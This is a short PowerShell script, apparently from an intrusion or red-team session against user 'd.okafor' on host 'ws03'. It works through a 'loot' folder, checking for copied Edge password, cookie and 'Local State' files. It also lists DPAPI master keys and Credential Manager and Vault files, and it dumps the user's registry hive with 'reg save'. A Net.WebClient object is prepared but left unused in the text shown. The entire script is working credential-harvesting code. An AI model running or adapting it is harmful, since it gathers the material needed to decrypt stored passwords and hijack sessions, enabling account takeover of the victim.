$ErrorActionPreference='Continue'
$W='ws03'; $U='d.okafor'; $S='S-1-5-21-2125119760-3374649821-188723107-1120'; $L="C:\Temp\loot\$W"; $P='C:\Temp\push'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
$files=@("$L\${U}_AppData_Local_Microsoft_Edge_User Data_Local State","$L\${U}_AppData_Local_Microsoft_Edge_User Data_Default_Login Data","$L\${U}_AppData_Local_Microsoft_Edge_User Data_Default_Login Data For Account","$L\${U}_AppData_Local_Microsoft_Edge_User Data_Default_Network_Cookies","$L\${U}_AppData_Local_Microsoft_Edge_User Data_Default_Web Data")
foreach($f in $files){ if(Test-Path -LiteralPath $f){ "SRC $((Get-Item -LiteralPath $f).Length) $f" } else { "NOSRC $f" } }
"=== PROT"
Get-ChildItem -LiteralPath "$L\${U}_AppData_Roaming_Microsoft_Protect_$S" -Recurse -EA 0 | % { "$($_.Length)|$($_.Name)" }
"=== CRED"
Get-ChildItem -LiteralPath "$L\${U}_AppData_Local_Microsoft_Credentials","$L\${U}_AppData_Roaming_Microsoft_Credentials","$L\${U}_AppData_Local_Microsoft_Vault","$L\${U}_AppData_Roaming_Microsoft_Vault" -Recurse -EA 0 | % { "$($_.Length)|$($_.FullName)" }
"=== NTUSER"
& cmd.exe /c "reg.exe save HKU\$S C:\Temp\loot\$W\NTUSER.DAT /y" 2>&1 | Select -First 3
"NT=" + (Get-Item "C:\Temp\loot\$W\NTUSER.DAT" -EA 0).Length
